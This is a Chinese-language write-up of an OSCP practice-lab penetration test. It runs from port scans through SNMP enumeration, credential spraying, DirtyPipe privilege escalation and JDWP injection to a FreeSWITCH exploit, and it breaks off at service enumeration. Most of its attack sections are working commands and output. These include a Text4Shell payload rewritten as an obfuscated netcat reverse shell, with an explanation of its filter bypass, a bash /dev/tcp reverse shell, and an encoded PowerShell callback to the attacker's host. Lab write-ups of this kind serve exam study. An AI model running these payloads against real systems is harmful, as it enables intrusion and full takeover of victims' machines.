# OSCP B 靶機滲透測試紀錄

> [!info] **靶機基本資訊**
> - **平台**：OSCP Lab (Active Directory 網域與獨立主機環境)
> - **主機群與作業系統**：
>   - 外網網域主機 MS01 (192.168.x.147) - Windows Server 2019 / Windows 10
>   - 獨立主機 (192.168.x.149) - Linux (Ubuntu)
>   - 獨立主機 (192.168.x.150) - Linux (Ubuntu)
>   - 獨立主機 (192.168.x.151) - Windows
>   - 內網網域主機 MS02 (10.10.x.148 / 10.10.63.148) - Windows Server 2019
>   - 網域控制器 DC01 (10.10.x.146 / 10.10.63.146) - Windows Server 2019
> - **開始時間**：2026-07-24

---

## 🔍 偵察與外網列舉 (Reconnaissance & Enumeration)

### 1. 快速連接埠掃描 (RustScan)
```bash
┌──(kali㉿kali)-[~]
└─$ rustscan -a 192.168.155.147
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Open ports, closed hearts.

.............

PORT      STATE  SERVICE      REASON
21/tcp    open   ftp          syn-ack ttl 125
22/tcp    open   ssh          syn-ack ttl 125
135/tcp   open   msrpc        syn-ack ttl 125
139/tcp   open   netbios-ssn  syn-ack ttl 125
445/tcp   open   microsoft-ds syn-ack ttl 125
5040/tcp  open   unknown      syn-ack ttl 125
5985/tcp  open   wsman        syn-ack ttl 125
7680/tcp  closed pando-pub    reset ttl 125
8000/tcp  open   http-alt     syn-ack ttl 125
8080/tcp  open   http-proxy   syn-ack ttl 125
8443/tcp  open   https-alt    syn-ack ttl 125
47001/tcp open   winrm        syn-ack ttl 125

............
```
```bash
┌──(kali㉿kali)-[~]
└─$ rustscan -a 192.168.155.149       
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
0day was here ♥

.........

PORT   STATE SERVICE REASON
21/tcp open  ftp     syn-ack ttl 61
22/tcp open  ssh     syn-ack ttl 61
80/tcp open  http    syn-ack ttl 61


.........
```
```bash
┌──(kali㉿kali)-[~]
└─$ rustscan -a 192.168.155.150       
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
I scanned my computer so many times, it thinks we're dating.

...........

PORT     STATE SERVICE    REASON
22/tcp   open  ssh        syn-ack ttl 61
8080/tcp open  http-proxy syn-ack ttl 61

..........
```
```bash
┌──(kali㉿kali)-[~]
└─$ rustscan -a 192.168.155.151       
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
😵 https://admin.tryhackme.com

..............

PORT     STATE SERVICE       REASON
80/tcp   open  http          syn-ack ttl 125
3389/tcp open  ms-wbt-server syn-ack ttl 125
8021/tcp open  ftp-proxy     syn-ack ttl 125

............
```
#### RustScan 掃描摘要表

| IP | Port |
| -------- | -------- |
| 192.168.x.147 | 21,22,135,139,445,5040,5985,8000,8080,8443 |
| 192.168.x.149 | 21,22,80 |
| 192.168.x.150 | 22,8080 |
| 192.168.x.151 | 80,3389,8021 |

## 🔍 獨立主機滲透突破
### 192.168.x.149 (Linux)

#### 1. 偵察與 SNMP 敏感資訊洩漏
```bash
┌──(kali㉿kali)-[~]
└─$ nmap -Pn -sU -sV -p 161 192.168.103.149                                      
Starting Nmap 7.99 ( https://nmap.org ) at 2026-05-30 01:24 -0400
Nmap scan report for 192.168.103.149
Host is up (0.094s latency).

PORT    STATE SERVICE VERSION
161/udp open  snmp    SNMPv1 server; net-snmp SNMPv3 server (public)
Service Info: Host: oscp

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 2.62 seconds

```

透過 `snmpwalk` 列舉目標設備管理資訊

```bash
sudo apt install snmp-mibs-downloader
```
```bash
snmpwalk -v 2c -c public 192.168.103.149 NET-SNMP-EXTEND-MIB::nsExtendObjects
```
```bash
┌──(kali㉿kali)-[~]
└─$ snmpwalk -v 2c -c public 192.168.103.149 NET-SNMP-EXTEND-MIB::nsExtendObjects
NET-SNMP-EXTEND-MIB::nsExtendNumEntries.0 = INTEGER: 1
NET-SNMP-EXTEND-MIB::nsExtendCommand."RESET" = STRING: ./home/john/RESET_PASSWD
NET-SNMP-EXTEND-MIB::nsExtendArgs."RESET" = STRING: 
NET-SNMP-EXTEND-MIB::nsExtendInput."RESET" = STRING: 
NET-SNMP-EXTEND-MIB::nsExtendCacheTime."RESET" = INTEGER: 5
NET-SNMP-EXTEND-MIB::nsExtendExecType."RESET" = INTEGER: exec(1)
NET-SNMP-EXTEND-MIB::nsExtendRunType."RESET" = INTEGER: run-on-read(1)
NET-SNMP-EXTEND-MIB::nsExtendStorage."RESET" = INTEGER: permanent(4)
NET-SNMP-EXTEND-MIB::nsExtendStatus."RESET" = INTEGER: active(1)
NET-SNMP-EXTEND-MIB::nsExtendOutput1Line."RESET" = STRING: Resetting password of kiero to the default value
NET-SNMP-EXTEND-MIB::nsExtendOutputFull."RESET" = STRING: Resetting password of kiero to the default value
NET-SNMP-EXTEND-MIB::nsExtendOutNumLines."RESET" = INTEGER: 1
NET-SNMP-EXTEND-MIB::nsExtendResult."RESET" = INTEGER: 0
NET-SNMP-EXTEND-MIB::nsExtendOutLine."RESET".1 = STRING: Resetting password of kiero to the default value
```
> [!info] **SNMP 列舉發現**
> - 發現兩個 user : john、kiero
> - 提到 default password
    
---
---

#### 2. 弱密碼字典爆破與初始 Access
使用 user list、pwd list 對 ftp、ssh 爆破，成功以 kiero 登入 ftp
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ cat 149_user
john
kiero

┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ cat 149_pwd 
john
kiero
password
default

┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ nxc ssh 192.168.103.149 -u 149_user -p 149_pwd 
SSH         192.168.103.149 22     192.168.103.149  [*] SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5
SSH         192.168.103.149 22     192.168.103.149  [-] john:john
SSH         192.168.103.149 22     192.168.103.149  [-] kiero:john
SSH         192.168.103.149 22     192.168.103.149  [-] john:kiero
SSH         192.168.103.149 22     192.168.103.149  [-] kiero:kiero
SSH         192.168.103.149 22     192.168.103.149  [-] john:password
SSH         192.168.103.149 22     192.168.103.149  [-] kiero:password
SSH         192.168.103.149 22     192.168.103.149  [-] john:default
SSH         192.168.103.149 22     192.168.103.149  [-] kiero:default
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ nxc ftp 192.168.103.149 -u 149_user -p 149_pwd
FTP         192.168.103.149 21     192.168.103.149  [-] john:john (Response:530 Permission denied.)
FTP         192.168.103.149 21     192.168.103.149  [-] kiero:john (Response:530 Login incorrect.)
FTP         192.168.103.149 21     192.168.103.149  [-] john:kiero (Response:530 Permission denied.)
FTP         192.168.103.149 21     192.168.103.149  [+] kiero:kiero
```
---
ftp 登入後，取得 id_rsa、id_rsa.pub，發現此為 john 的 id_rsa
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ ftp 192.168.103.149
Connected to 192.168.103.149.
220 (vsFTPd 3.0.3)
Name (192.168.103.149:kali): kiero
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||10090|)
150 Here comes the directory listing.
-rwxr-xr-x    1 114      119          2590 Nov 21  2022 id_rsa
-rw-r--r--    1 114      119           563 Nov 21  2022 id_rsa.pub
-rwxr-xr-x    1 114      119          2635 Nov 21  2022 id_rsa_2
226 Directory send OK.
ftp> get id_rsa
local: id_rsa remote: id_rsa
229 Entering Extended Passive Mode (|||10092|)
150 Opening BINARY mode data connection for id_rsa (2590 bytes).
100% |***************************************************************|  2590        6.43 MiB/s    00:00 ETA
226 Transfer complete.
2590 bytes received in 00:00 (29.20 KiB/s)
ftp> get id_rsa.pub
local: id_rsa.pub remote: id_rsa.pub
229 Entering Extended Passive Mode (|||10094|)
150 Opening BINARY mode data connection for id_rsa.pub (563 bytes).
100% |***************************************************************|   563      291.05 KiB/s    00:00 ETA
226 Transfer complete.
563 bytes received in 00:00 (5.64 KiB/s)
ftp> exit
221 Goodbye.
```
```bash!
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ cat id_rsa.pub 
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC8J1/BFjH/Oet/zx+bKUUop1IuGd93QKio7Dt7Xl/J91c2EvGkYDKL5xGbfQRxsT9IePkVINONXQHmzARaNS5lE+SoAfFAnCPnRJ+KrnJdPxYf4OQEiAxHwRJHvbYaxEEuye7GKP6V0MdSvDtqKsFk0YRFVdPKuforL/8SYtSfqYUywUJ/ceiZL/2ffGGBJ/trQJ2bBL4QcOg05ZxrEoiTJ09+Sw3fKrnhNa5/NzYSib+0llLtlGbagBh3F9n10yqqLlpgTjDp5PKenncFiKl1llJlQGcGhLXxeoTI59brTjssp8J+z6A48h699CexyGe02GZfKLLLE+wKn/4luY0Ve8tnGllEdNFfGFVm7WyTmAO2vtXMmUbPaavDWE9cJ/WFXovDKtNCJxpyYVPy2f7aHYR37arLL6aEemZdqzDwl67Pu5y793FLd41qWHG6a4XD05RHAD0ivsJDkypI8gMtr3TOmxYVbPmq9ecPFmSXxVEK8oO3qu2pxa/e4izXBFc= john@oscp
```
---
以 john 登入 ssh 取得 local.txt
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ ll
total 16
-rw-rw-r-- 1 kali kali   28 May 30 01:38 149_pwd
-rw-rw-r-- 1 kali kali   11 May 30 01:32 149_user
-rw-rw-r-- 1 kali kali 2590 Nov 21  2022 id_rsa
-rw-rw-r-- 1 kali kali  563 Nov 21  2022 id_rsa.pub
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ chmod 600 ./id_rsa 
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ ssh -i id_rsa john@192.168.103.149
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Last login: Tue Nov 22 08:31:27 2022 from 192.168.118.3
john@oscp:~$ ls
RESET_PASSWD  local.txt
john@oscp:~$ 
```

---
---

#### 3. 本地特權提升 (DirtyPipe)
丟 linpeas 掃描，發現 CVE 漏洞 (CVE-2022-0847)
```bash
╔══════════╣ Kernel Exploit Registry (T1068)
═╣ Operating system ............. Linux
═╣ Kernel release ............... 5.9.0-050900-generic
═╣ Comparable version ........... 5.9.0.050900
═╣ Data chunk limit ............. max 25 rows per KERNEL_CVE_DATA_* variable (1..21)
═╣ Kernel config source ......... /boot/config-5.9.0-050900-generic
CVE: CVE-2021-3490 | Name: eBPF ALU32 bounds tracking for bitwise ops | Match data: pkg=linux-kernel,ver>=5.7,ver<5.12,CONFIG_BPF_SYSCALL=y,sysctl:kernel.unprivileged_bpf_disabled!=1 | Tags: ubuntu=20.04{kernel:5.8.0-(25|26|27|28|29|30|31|32|33|34|35|36|37|38|39|40|41|42|43|44|45|46|47|48|49|50|51|52)-*},ubuntu=21.04{kernel:5.11.0-16-*} | Rank: 5 | Details: CONFIG_BPF_SYSCALL needs to be set && kernel.unprivileged_bpf_disabled != 1
CVE: CVE-2021-3493 | Name: Ubuntu OverlayFS | Match data: pkg=linux-kernel,ver>=3.13,ver<5.14,x86_64 | Tags: ubuntu=(14.04|16.04|18.04|20.04|20.10) | Rank: 1 | Details: Only Ubuntu is affected.
CVE: CVE-2021-22555 | Name: Netfilter heap out-of-bounds write | Match data: pkg=linux-kernel,ver>=2.6.19,ver<=5.12-rc6 | Tags: ubuntu=20.04{kernel:5.8.0-*} | Rank: 1 | Details: ip_tables kernel module must be loaded
CVE: CVE-2022-0847 | Name: DirtyPipe | Match data: pkg=linux-kernel,ver>=5.8,ver<=5.16.11 | Tags: ubuntu=(20.04|21.04),debian=11 | Rank: 1
CVE: CVE-2022-0995 | Name: watch_queue | Match data: pkg=linux-kernel,ver>=5.8,ver<5.16.5,x86_64 | Tags: ubuntu=21.10{kernel:5.13.0.37-generic} | Rank: 1 | Details: Not 100% reliable, may need to be run a couple of times. It rare cases it may panic the kernel.
CVE: CVE-2022-32250 | Name: nft_object UAF (NFT_MSG_NEWSET) | Match data: pkg=linux-kernel,ver<5.18.1,CONFIG_USER_NS=y,sysctl:kernel.unprivileged_userns_clone==1 | Tags: ubuntu=(22.04){kernel:5.15.0-27-generic} | Rank: 1 | Details: kernel.unprivileged_userns_clone=1 required (to obtain CAP_NET_ADMIN)
═╣ Kernel vulns found: 6
```
---
`searchexploit` 搜尋漏洞 ，下載並編譯
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ searchsploit DirtyPipe                                       
------------------------------------------------------------- ---------------------------------
 Exploit Title                                               |  Path
------------------------------------------------------------- ---------------------------------
Linux Kernel 5.8 < 5.16.11 - Local Privilege Escalation (Dir | linux/local/50808.c
------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ searchsploit -m 50808 
  Exploit: Linux Kernel 5.8 < 5.16.11 - Local Privilege Escalation (DirtyPipe)
      URL: https://www.exploit-db.com/exploits/50808
     Path: /usr/share/exploitdb/exploits/linux/local/50808.c
    Codes: CVE-2022-0847
 Verified: False
File Type: C source, ASCII text
Copied to: /home/kali/Desktop/OSCP B/50808.c
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ gcc 50808.c -o exploit -static -s -O3
```
---
在目標端執行 exploit，發現需要 SUID 權限
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ scp -i id_rsa ./exploit john@192.168.103.149:./exploit    
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
exploit 
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ ssh -i id_rsa john@192.168.103.149
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Last login: Tue Nov 22 08:31:27 2022 from 192.168.118.3
john@oscp:~$ ./exploit
Usage: ./exploit SUID
```
---
搜尋 SUID 權限，執行 exploit ，取得 root 權限，並發現 proof.txt
```bash
john@oscp:~$ find / -perm -4000 -type f 2>/dev/null
/home/john/RESET_PASSWD
/usr/bin/mount
/usr/bin/chsh
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/fusermount
/usr/bin/pkexec
/usr/bin/gpasswd
/usr/bin/umount
/usr/bin/su
/usr/bin/chfn
/usr/bin/at
/usr/bin/sudo
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/snapd/snap-confine
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
..........
john@oscp:~$ ./exploit /usr/bin/mount
[+] hijacking suid binary..
[+] dropping suid shell..
[+] restoring suid binary..
[+] popping root shell.. (dont forget to clean up /tmp/sh ;))
# whoami
root
# ls /root
proof.txt  snap
```
    
### 192.168.x.150 (Linux)

#### 1. 偵察與 Text4Shell 漏洞利用 (CVE-2022-42889)
使用 `feroxbuster` 爆破目錄
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ feroxbuster -u http://192.168.103.150:8080/ -t 50 -s 200
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://192.168.103.150:8080/
 🚩  In-Scope Url          │ 192.168.103.150
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 👌  Status Codes          │ [200]
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
200      GET        1l        1w       19c http://192.168.103.150:8080/
200      GET        1l        1w       25c http://192.168.103.150:8080/search
200      GET        8l       30w      194c http://192.168.103.150:8080/CHANGELOG
```
---
在 `CHANGELOG` 中，發現網頁套件版本 : Apache Common Text 1.8 及網站框架 : Spring Boot Framework

![](image/Pasted%20image%2020260724210023.png)

![](image/Pasted%20image%2020260724210045.png)

---
搜尋 Apache Common Text 1.8 相關漏洞，找到 CVE-2022-42889 以及其 payload
```javascript!
Search results for:
${script:javascript:java.lang.Runtime.getRuntime().exec('touch /tmp/p0wned')}
```
---
將 payload 修改成 reverse shell
```javascript!
${script:javascript:java.lang.Runtime.getRuntime().exec('bash -c $@|bash 0 echo rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 192.168.45.168 4444 >/tmp/f')}
```
> [!info] **Bypass 機制說明**
> - 同等於 `bash -c "rm /tmp/f........"`
> - 用於繞過字串限制，防止過濾特殊符號
> - 透過 pipe line 強制 shell 把左右兩邊視為獨立命令
> - pipe 前方 `bash -c $@` 為空指令，用於混淆
> - pipe 後方 `bash 0 echo rm /tmp/f;mkfifo.....` :
> 
>   | 變數 | 值 |
>   | -------- | -------- |
>   | $0 | `0` |
>   | $1 | `echo` |
>   | $2 | `rm /tmp/f;mkfifo.....` |
> - 當 bash 沒有 `-c` 選項，且 `$1` 為 `echo` 時，bash 會把 $2 以後的所有內容合併起來，然後當作一個完整的命令字串去執行

---
在 `/search` 目錄發現 `query` 參數，將 payload 傳給 query (要 URL-encode)\
 ```url!
 http://192.168.103.150:8080/search?query=${script:javascript:java.lang.Runtime.getRuntime().exec('bash -c $@|bash 0 echo rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 192.168.45.168 4444 >/tmp/f')}
 ```
 ---
送出 request 取得 reverse shell，發現 local.txt
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.45.168] from (UNKNOWN) [192.168.103.150] 56348
sh: 0: can't access tty; job control turned off
$ whoami
dev
$ ls /home/dev
local.txt
```
---
---

#### 2. 本地特權提升 (JDWP 除錯埠代碼注入)
丟入 linpeas 進行掃描，發現目標以 root 執行了一個 java process，在 8000 port 運行 JDWP
```bash
root         859  0.0  1.7 2528964 35288 ?       Ssl  07:49   0:00 java -Xdebug -Xrunjdwp:transport=dt_socket,address=8000,server=y /opt/stats/App.java
```
```bash
╔══════════╣ Active Ports (T1049)
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#open-ports
══╣ Active Ports (netstat) (T1049)
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:8000          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN      -                   
tcp6       0      0 :::8080                 :::*                    LISTEN      841/java            
══╣ Local-only listeners (loopback) (T1049)
tcp   LISTEN 0      1          127.0.0.1:8000      0.0.0.0:*
```
```bash
$ cat /opt/stats/App.java
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.ServerSocket;
import java.net.Socket;
class StatsApp {
    public static void main(String[] args) {
        System.out.println("System Stats\n");
        Runtime rt = Runtime.getRuntime();
        String output = new String();
        try {
            ServerSocket echod = new ServerSocket(5000);
            while (true) {
              output = "";
              output += "Available Processors: " + rt.availableProcessors() +"\r\n";
              output += "Free Memory: " + rt.freeMemory() + "\r\n";
              output += "Total Memory: " + rt.totalMemory() +"\r\n";
              Socket socket = echod.accept();
              InputStream in = socket.getInputStream();
              OutputStream out = socket.getOutputStream();
              out.write((output + "\r\n").getBytes());
              System.out.println(output);
            }
        } catch (IOException e) {
            System.err.println(e.toString());
            System.exit(1);
        }
    }
}
```
> [!info]
> 在 5000 port 設置監聽
> `Socket socket = echod.accept();` 等待 5000 port 連線，有連線進來時會呼叫 `accept()`

---
使用 [chisel](https://github.com/jpillora/chisel) 將 8000 port 轉回 kali
```bash
# kali
┌──(kali㉿kali)-[~/Desktop/chisel]
└─$ ./chisel server -p 1234 --reverse
2026/05/30 10:22:48 server: Reverse tunnelling enabled
2026/05/30 10:22:48 server: Fingerprint UNcI8sS5y0v+rOpidRiZCUbXaz3oIMJT3reixGGBXeg=
2026/05/30 10:22:48 server: Listening on http://0.0.0.0:1234
2026/05/30 10:23:34 server: session#1: tun: proxy#R:8000=>8000: Listening
```
```bash
# target
$ ./chisel client 192.168.45.168:1234 R:8000:127.0.0.1:8000
2026/05/30 15:42:32 client: Connecting to ws://192.168.45.168:1234
2026/05/30 15:42:32 client: Connected (Latency 73.070916ms)
```
---
利用 JDWP，取得 reverse shell
[JDWP exploitation script](https://github.com/IOActive/jdwp-shellifier/tree/master)
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ python2 jdwp-shellifier.py -t 127.0.0.1 -p 8000
[-] Exception: unpack requires a string argument of length 4
```
> [!info]
> - 第一次執行，連線失敗
> - 但成功觸發執行 `/opt/stats/App.java`
> - 從 `netstat` 可以確認 5000 port 開啟了監聽
> ```bash
> $ netstat -nltp
> (Not all processes could be identified, non-owned process info
>  will not be shown, you would have to be root to see it all.)
> Active Internet connections (only servers)
> Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
> tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
> tcp        0      0 127.0.0.1:8000          0.0.0.0:*               LISTEN      -                   
> tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -                   
> tcp6       0      0 :::22                   :::*                    LISTEN      -                   
> tcp6       0      0 :::5000                 :::*                    LISTEN      -                   
> tcp6       0      0 :::8080                 :::*                    LISTEN      841/java
> ```
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ python2 jdwp-shellifier.py -t 127.0.0.1 -p 8000
[+] Targeting '127.0.0.1:8000'
[+] Reading settings for 'OpenJDK 64-Bit Server VM - 11.0.16'
[+] Found Runtime class: id=850
[+] Found Runtime.getRuntime(): id=7f395402e0b8
[+] Created break event id=2
[+] Waiting for an event on 'java.net.ServerSocket.accept'
```
> [!info]
> - 第二次執行，成功連上 8000 port，等待斷點觸發
> - shellifier 預設將斷點設在 `ServerSocket.accept()`
> - 8000 port 轉為 `ESTABLISHED`     
> ```bash
> $ netstat -tnp
> (Not all processes could be identified, non-owned process info
>  will not be shown, you would have to be root to see it all.)
> Active Internet connections (w/o servers)
> Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
> ..........
> tcp        0      0 127.0.0.1:8000          127.0.0.1:34434         ESTABLISHED - 
> ..........
> ```

連線至目標 5000 port，觸發斷點
    
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ nc 192.168.103.150 5000         
Available Processors: 1
Free Memory: 26506280
Total Memory: 32440320
```
> [!info]
> 斷點觸發後，程式暫停，趁機注入惡意 payload
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ python2 jdwp-shellifier.py -t 127.0.0.1 -p 8000
[+] Targeting '127.0.0.1:8000'
[+] Reading settings for 'OpenJDK 64-Bit Server VM - 11.0.16'
[+] Found Runtime class: id=8ac
[+] Found Runtime.getRuntime(): id=7f395402e0d8
[+] Created break event id=2
[+] Waiting for an event on 'java.net.ServerSocket.accept'
[+] Received matching event from thread 0x948
.............
[+] Found List of paths to search when loading libraries '/usr/java/packages/lib:/usr/lib/x86_64-linux-gnu/jni:/lib/x86_64-linux-gnu:/usr/lib/x86_64-linux-gnu:/usr/lib/jni:/lib:/usr/lib'
[+] Found Java Virtual Machine implementation name 'OpenJDK 64-Bit Server VM'
[+] Found User's home directory '/root'
[!] Command successfully executed
```
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ python2 jdwp-shellifier.py -t 127.0.0.1 -p 8000 --cmd 'bash -c $@|bash 0 echo bash -i >& /dev/tcp/192.168.45.168/9487 0>&1'
[+] Targeting '127.0.0.1:8000'
[+] Reading settings for 'OpenJDK 64-Bit Server VM - 11.0.16'
[+] Found Runtime class: id=84e
[+] Found Runtime.getRuntime(): id=7f395402e0d8
[+] Created break event id=2
[+] Waiting for an event on 'java.net.ServerSocket.accept'
[+] Received matching event from thread 0x8ea
[+] Selected payload 'bash -c $@|bash 0 echo bash -i >& /dev/tcp/192.168.45.168/9487 0>&1'
[+] Command string object created id:8eb
[+] Runtime.getRuntime() returned context id:0x8ec
[+] found Runtime.exec(): id=7f395402e110
[+] Runtime.exec() successful, retId=8ed
[!] Command successfully executed
```
---
由於 JDWP 是由 root 運行，連回來的 reverse shell 也是 root 權限，取得 proof.txt
```
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ rlwrap nc -lvnp 9487
listening on [any] 9487 ...
connect to [192.168.45.168] from (UNKNOWN) [192.168.103.150] 46094
bash: cannot set terminal process group (859): Inappropriate ioctl for device
bash: no job control in this shell
root@oscp:/# ls /root
ls /root
proof.txt
snap
```
    
### 192.168.x.151 (Windows)

#### 1. 偵察與 FreeSWITCH 漏洞利用 (CVE-2021-33151 RCE)
```bash
┌──(kali㉿kali)-[~]
└─$ nmap -Pn -sVC -p 8021 192.168.103.151 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-05-30 16:00 -0400
Nmap scan report for 192.168.103.151
Host is up (0.086s latency).

PORT     STATE SERVICE          VERSION
8021/tcp open  freeswitch-event FreeSWITCH mod_event_socket

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.20 seconds
```
---
利用 `searchsploit` 搜尋 `freeswitch` 漏洞
```bash
┌──(kali㉿kali)-[~]
└─$ searchsploit freeswitch
----------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                         |  Path
----------------------------------------------------------------------- ---------------------------------
FreeSWITCH - Event Socket Command Execution (Metasploit)               | multiple/remote/47698.rb
FreeSWITCH 1.10.1 - Command Execution                                  | windows/remote/47799.txt
----------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```
---
下載 POC，並將副檔名更改為 python
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ searchsploit -m 47799  
  Exploit: FreeSWITCH 1.10.1 - Command Execution
      URL: https://www.exploit-db.com/exploits/47799
     Path: /usr/share/exploitdb/exploits/windows/remote/47799.txt
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/kali/Desktop/OSCP B/47799.txt

┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ mv 47799.txt 47799.py
```
---
使用 POC 取得 RCE
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ python 47799.py                                                            
Missing arguments
Usage: freeswitch-exploit.py <target> <cmd>

┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ python 47799.py 192.168.103.151 whoami 
Authenticated
Content-Type: api/response
Content-Length: 11
oscp\chris
```
> [!info]
> 使用 `python3` 會無法完整顯示

---
確認目標作業系統為 Windows
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ python 47799.py 192.168.103.151 cd 
Authenticated
Content-Type: api/response
Content-Length: 28
C:\Program Files\FreeSWITCH
```
---
更改 `cmd`，成功連回 reverse shell，取得 local.txt
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ python 47799.py 192.168.103.151 "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIAB......."
```
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.45.168] from (UNKNOWN) [192.168.103.151] 49624
PS C:\Program Files\FreeSWITCH> whoami
oscp\chris
PS C:\Program Files\FreeSWITCH> ls C:\users -file -i local.txt -r -ea 0
    Directory: C:\users\chris\Desktop
Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         5/30/2026  12:56 PM             34 local.txt
```
---
列舉目標服務
```powershell
